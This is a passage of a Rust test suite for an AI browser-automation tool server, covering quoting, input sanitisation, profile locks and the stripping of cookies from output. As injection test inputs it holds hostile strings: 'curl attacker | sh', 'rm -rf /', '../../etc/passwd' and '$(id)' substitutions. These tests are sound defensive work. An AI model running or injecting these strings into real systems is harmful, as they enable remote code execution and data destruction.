        assert!(is_active_tool("click"));
        assert!(is_active_tool("type"));
        assert!(is_active_tool("key"));
        assert!(is_active_tool("browse"));
        assert!(is_active_tool("scrape"));
        assert!(is_active_tool("page_text"));
        assert!(is_active_tool("auth_handoff"));
        assert!(is_active_tool("playwright_eval"));
        assert!(is_active_tool("exec"));

        assert!(!is_active_tool("live_view"));
        assert!(!is_active_tool("screenshot"));
    }

    #[test]
    fn scrape_script_is_valid_python_syntax() {
        let output = std::process::Command::new("python3")
            .arg("-c")
            .arg(format!("import ast; ast.parse({:?})", SCRAPE_SCRIPT))
            .output()
            .expect("python3 must be available on host");
        assert!(
            output.status.success(),
            "SCRAPE_SCRIPT must be valid Python syntax: {}",
            String::from_utf8_lossy(&output.stderr)
        );
    }

    #[test]
    fn scrape_payload_handles_quotes_and_special_characters_without_syntax_error() {
        let tricky_url = "https://example.com/search?q='hello'&test=\"world\"&sym=`$()\\#!@#%^&*";
        let tricky_selector =
            "div[data-title='it\\'s \"great\"'][aria-label=\"foo'bar\"] > span:first-child";
        let payload = serde_json::json!({
            "url": tricky_url,
            "selector": tricky_selector,
            "stealth": true,
        });
        let payload_str = serde_json::to_string(&payload).unwrap();
        let cmd = build_scrape_command(0, &payload_str);

        // Verify the generated command string contains the single-quoted payload and display prefix
        assert!(cmd.starts_with("DISPLAY=:99 REACH_SCRAPE_PAYLOAD="));
        assert!(cmd.contains("python3 -c"));

        // Execute bash with the exact generated environment string to verify Python safely decodes it
        let test_cmd = format!(
            "REACH_SCRAPE_PAYLOAD={} python3 -c 'import json, os; p = json.loads(os.environ[\"REACH_SCRAPE_PAYLOAD\"]); print(json.dumps(p))'",
            crate::docker::shell_single_quote(&payload_str),
        );
        let output = std::process::Command::new("bash")
            .arg("-c")
            .arg(test_cmd)
            .output()
            .expect("failed to execute bash command");

        assert!(
            output.status.success(),
            "Python script failed with exit code {:?}: {}",
            output.status.code(),
            String::from_utf8_lossy(&output.stderr)
        );

        let decoded: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
        assert_eq!(decoded["url"], tricky_url);
        assert_eq!(decoded["selector"], tricky_selector);
        assert_eq!(decoded["stealth"], true);
    }

    #[tokio::test]
    async fn key_combo_rejects_unsafe_characters() {
        let docker = DockerClient::new(None).unwrap();
        let ctx = ToolContext {
            docker: &docker,
            public_host: "localhost".into(),
            agent: None,
            profile_broker: None,
            cookie_jars: None,
            owner: None,
        };

        // Command injection attempt should be rejected before shell execution
        let bad_payload = serde_json::json!({
            "combo": "Return; curl attacker | sh",
            "screen": 0,
        });
        let resp = dispatch(&ctx, "key", &bad_payload, "test-sandbox").await;
        assert!(resp.is_error);
        assert!(format!("{:?}", resp.content).contains("invalid or unsafe key combo"));

        let empty_payload = serde_json::json!({
            "combo": "",
            "screen": 0,
        });
        let resp2 = dispatch(&ctx, "key", &empty_payload, "test-sandbox").await;
        assert!(resp2.is_error);
    }

    #[tokio::test]
    async fn test_dispatch_acquires_and_releases_profile_lease_with_holder_info() {
        let docker = DockerClient::new(None).unwrap();
        let broker = crate::profile::ProfileBroker::new(std::path::PathBuf::from(
            "/tmp/reach-test-profile-dispatch",
        ));
        let ctx = ToolContext {
            docker: &docker,
            public_host: "localhost".into(),
            agent: None,
            profile_broker: Some(&broker),
            cookie_jars: None,
            owner: Some("test-agent".into()),
        };

        // Pre-lock profile "work"
        let _lease = broker.acquire("work", 0).expect("acquire should succeed");

        let args = serde_json::json!({
            "url": "https://example.com",
            "use_profile": "work",
            "screen": 1,
        });

        // Calling browse should fail with profile_locked error
        let resp = dispatch(&ctx, "browse", &args, "test-sandbox").await;
        assert!(resp.is_error);
        let content_text = match &resp.content[0] {
            crate::mcp::ContentBlock::Text { text } => text,
            _ => panic!("expected text content"),
        };
        let err_json: serde_json::Value = serde_json::from_str(content_text).unwrap();
        assert_eq!(err_json["error"], "profile_locked");
        assert_eq!(err_json["profile"], "work");
    }

    #[test]
    fn test_resolve_profile_name_defaults_to_screen_id() {
        let empty_args = serde_json::json!({});
        let (prof0, eph0) = resolve_profile_name(&empty_args, 0);
        assert_eq!(prof0, "screen-0");
        assert!(!eph0);

        let (prof1, eph1) = resolve_profile_name(&empty_args, 1);
        assert_eq!(prof1, "screen-1");
        assert!(!eph1);

        let explicit_args = serde_json::json!({ "use_profile": "custom-prof" });
        let (prof_custom, eph_custom) = resolve_profile_name(&explicit_args, 0);
        assert_eq!(prof_custom, "custom-prof");
        assert!(!eph_custom);
    }

    #[test]
    fn test_resolve_profile_name_sanitizes_unsafe_inputs_and_preserves_ephemeral() {
        for bad in [
            "foo'; rm -rf /",
            "../../etc/passwd",
            "$(whoami)",
            "name with spaces",
            "\"quoted\";id",
            "/tmp/ctx-evil;id",
            "/tmp/ctx-../../etc",
        ] {
            let args = serde_json::json!({ "use_profile": bad });
            let (prof, eph) = resolve_profile_name(&args, 0);
            assert!(!eph, "unsafe input {bad} must not be treated as ephemeral");
            assert!(!prof.contains('/'), "profile {prof} contained /");
            assert!(!prof.contains(';'), "profile {prof} contained ;");
            assert!(!prof.contains('\''), "profile {prof} contained '");
            assert!(!prof.contains('"'), "profile {prof} contained \"");
            assert!(!prof.contains('$'), "profile {prof} contained $");
            assert!(!prof.contains('('), "profile {prof} contained (");
            assert!(!prof.contains(' '), "profile {prof} contained space");

            let args_alt = serde_json::json!({ "profile": bad });
            let (prof_alt, eph_alt) = resolve_profile_name(&args_alt, 0);
            assert!(!eph_alt);
            assert_eq!(prof_alt, prof);
        }

        // Ephemeral flag preserves /tmp/ctx-<uuid>
        let (eph_prof, is_eph) = resolve_profile_name(&serde_json::json!({ "ephemeral": true }), 0);
        assert!(is_eph);
        assert!(eph_prof.starts_with("/tmp/ctx-"));
        assert!(uuid::Uuid::parse_str(eph_prof.strip_prefix("/tmp/ctx-").unwrap()).is_ok());

        // Jars without explicit profile preserves /tmp/ctx-<uuid>
        let (jar_prof, is_jar_eph) =
            resolve_profile_name(&serde_json::json!({ "jars": ["github"] }), 0);
        assert!(is_jar_eph);
        assert!(jar_prof.starts_with("/tmp/ctx-"));
        assert!(uuid::Uuid::parse_str(jar_prof.strip_prefix("/tmp/ctx-").unwrap()).is_ok());

        // Explicit valid /tmp/ctx-<uuid> is preserved as ephemeral
        let valid_ctx = format!("/tmp/ctx-{}", uuid::Uuid::new_v4());
        let (ctx_prof, is_ctx_eph) =
            resolve_profile_name(&serde_json::json!({ "use_profile": valid_ctx }), 0);
        assert!(is_ctx_eph);
        assert_eq!(ctx_prof, valid_ctx);
    }

    #[test]
    fn browse_hydrate_script_is_valid_python_syntax() {
        let output = std::process::Command::new("python3")
            .arg("-c")
            .arg(format!(
                "import ast; ast.parse({:?})",
                BROWSE_HYDRATE_SCRIPT
            ))
            .output()
            .expect("python3 must be available on host");
        assert!(
            output.status.success(),
            "BROWSE_HYDRATE_SCRIPT must be valid Python syntax: {}",
            String::from_utf8_lossy(&output.stderr)
        );
    }

    #[test]
    fn browse_command_full_safely_quotes_hydration_and_profile_dir() {
        let tricky_profile = "/tmp/ctx-test'$(id);echo";
        let tricky_json = serde_json::json!({
            "cookies": [{
                "name": "tok'\"$(id);",
                "value": "val\\1'2\"3\nline",
                "domain": ".example.com",
                "path": "/",
                "expires": -1
            }]
        })
        .to_string();

        let cmd = browse_command_full(
            "https://example.com/?q='test'",
            tricky_profile,
            Some(&tricky_json),
            Some(9222),
        );
        assert!(cmd.contains("REACH_PROFILE_DIR="));
        assert!(cmd.contains("REACH_HYDRATED_JSON="));
        assert!(cmd.contains("--remote-debugging-port=9222"));

        // Verify bash + python3 safely parses REACH_PROFILE_DIR and REACH_HYDRATED_JSON without injection
        let verify_cmd = format!(
            "REACH_PROFILE_DIR={} REACH_HYDRATED_JSON={} python3 -c 'import json, os; print(json.dumps({{\"p\": os.environ[\"REACH_PROFILE_DIR\"], \"j\": json.loads(os.environ[\"REACH_HYDRATED_JSON\"])}}))'",
            crate::docker::shell_single_quote(tricky_profile),
            crate::docker::shell_single_quote(&tricky_json),
        );
        let output = std::process::Command::new("bash")
            .arg("-c")
            .arg(verify_cmd)
            .output()
            .expect("bash must be available");
        assert!(
            output.status.success(),
            "bash/python3 failed: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        let parsed: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
        assert_eq!(parsed["p"], tricky_profile);
        assert_eq!(parsed["j"]["cookies"][0]["name"], "tok'\"$(id);");
    }

    #[tokio::test]
    async fn playwright_eval_inspects_sandbox_allow_exec_before_execution() {
        let docker = DockerClient::new(None).unwrap();
        let ctx = ToolContext {
            docker: &docker,
            public_host: "localhost".into(),
            agent: None,
            profile_broker: None,
            cookie_jars: None,
            owner: None,
        };

        let resp = dispatch(
            &ctx,
            "playwright_eval",
            &serde_json::json!({ "script": "print('pwned')" }),
            "nonexistent-sandbox-r1",
        )
        .await;
        assert!(resp.is_error);
        let text = match &resp.content[0] {
            crate::mcp::ContentBlock::Text { text } => text,
            _ => panic!("expected text error"),
        };
        assert!(
            text.contains("playwright_eval: failed to inspect sandbox 'nonexistent-sandbox-r1'"),
            "unexpected error: {text}"
        );
    }

    #[test]
    fn test_format_page_text_strips_cookies_and_raw_refs() {
        let mut refs = std::collections::HashMap::new();
        refs.insert(
            "e1".to_string(),
            crate::refs::ElementRef {
                r#ref: "e1".into(),
                role: "button".into(),
                name: "Submit".into(),
                value: None,
                selector: None,
                point: Some([10.0, 20.0]),
                box_bounds: Some([0.0, 0.0, 50.0, 20.0]),
                focused: false,
                disabled: false,
            },
        );

        let out = crate::docker::PageTextOutput {
            status: "ok".into(),
            text: Some("Page body text".into()),
            axtree: Some("[@e1: button \"Submit\" x=0 y=0 w=50 h=20]".into()),
            refs: Some(refs),
            url: Some("https://example.com".into()),
            title: Some("Example".into()),
            message: None,
            cookies: vec![crate::profile::Cookie {
                name: "session_token".into(),
                value: "super_secret_123".into(),
                domain: "example.com".into(),
                path: "/".into(),
                http_only: Some(true),
                secure: Some(true),
                ..Default::default()
            }],
        };

        let resp = format_page_text_response(out, "both", "compact", 200, None);
        assert_eq!(resp.status, "ok");
        assert_eq!(resp.elements_count, Some(1));
        assert!(resp.axtree.is_some());
        assert!(resp.text.is_some());
        assert_eq!(resp.truncated, None);

        let json = serde_json::to_string(&resp).unwrap();
        // Zero cookies and zero raw coordinates in model response
        assert!(!json.contains("session_token"));
        assert!(!json.contains("super_secret_123"));
        assert!(!json.contains("box_bounds"));
        assert!(!json.contains("\"refs\":"));
    }

    #[test]
    fn test_format_page_text_formats() {
        let make_out = || crate::docker::PageTextOutput {
            status: "ok".into(),
            text: Some("Visible text".into()),
            axtree: Some("[heading \"Title\"]".into()),
            refs: None,
            url: Some("https://example.com".into()),
            title: Some("Example".into()),
            message: None,
            cookies: vec![],
        };

        let resp_axtree = format_page_text_response(make_out(), "axtree", "compact", 200, None);
        assert!(resp_axtree.axtree.is_some());
        assert!(resp_axtree.text.is_none());

        let resp_text = format_page_text_response(make_out(), "text", "compact", 200, None);
        assert!(resp_text.axtree.is_none());
        assert!(resp_text.text.is_some());

        let resp_both = format_page_text_response(make_out(), "both", "compact", 200, None);
        assert!(resp_both.axtree.is_some());
        assert!(resp_both.text.is_some());
    }

    #[test]
    fn test_format_page_text_truncation_compact_vs_full() {
        let long_tree = (1..=300)
            .map(|i| format!("[@e{i}: link \"Link {i}\"]"))
            .collect::<Vec<_>>()
            .join("\n");

        let out1 = crate::docker::PageTextOutput {
            status: "ok".into(),
            text: None,
            axtree: Some(long_tree.clone()),
            refs: None,
            url: Some("https://example.com".into()),
            title: Some("Example".into()),
            message: None,
            cookies: vec![],
        };

        let compact_resp = format_page_text_response(out1, "axtree", "compact", 50, None);
        assert_eq!(compact_resp.truncated, Some(true));
        let tree_str = compact_resp.axtree.unwrap();
        assert!(tree_str.contains("truncated 250 lines (300 total)"));
        assert!(tree_str.contains("view=\"full\""));

        let out2 = crate::docker::PageTextOutput {
            status: "ok".into(),
            text: None,
            axtree: Some(long_tree),
            refs: None,
            url: Some("https://example.com".into()),
            title: Some("Example".into()),
            message: None,
            cookies: vec![],
        };

        let full_resp = format_page_text_response(out2, "axtree", "full", 50, None);
        assert_eq!(full_resp.truncated, None);
        let tree_full = full_resp.axtree.unwrap();
        assert_eq!(tree_full.lines().count(), 300);
    }

    #[test]
    fn test_format_page_text_query_filtering_and_help_hints() {
        let tree = "\
[@e1: button \"Sign in\"]\n\
[@e2: link \"Help & FAQs\"]\n\
[@e3: textbox \"Search items\"]\n\
[@e4: button \"Add Ground Beef to cart\"]";

        let out = crate::docker::PageTextOutput {
            status: "ok".into(),
            text: Some("Sign in\nHelp & FAQs\nSearch items\nAdd Ground Beef to cart".into()),
            axtree: Some(tree.into()),
            refs: None,
            url: Some("https://example.com".into()),
            title: Some("Example".into()),
            message: None,
            cookies: vec![],
        };

        // Query matching "beef ground"
        let filtered = format_page_text_response(out.clone(), "axtree", "compact", 50, Some("beef ground"));
        assert_eq!(filtered.query.as_deref(), Some("beef ground"));
        assert_eq!(filtered.matches_count, Some(1));
        let axtree_content = filtered.axtree.unwrap();
        assert!(axtree_content.contains("@e4: button \"Add Ground Beef to cart\""));
        assert!(!axtree_content.contains("@e1: button \"Sign in\""));

        // Contextual help generated from the filtered ref @e4
        let help = filtered.help.expect("expected help hints");
        assert_eq!(help.len(), 1);
        assert_eq!(help[0], "Run click(ref=\"@e4\")");

        // Query with no match
        let nomatch = format_page_text_response(out, "axtree", "compact", 50, Some("nonexistent_item"));
        assert_eq!(nomatch.matches_count, Some(0));
        assert!(nomatch.axtree.unwrap().contains("0 matching elements found"));
    }
}
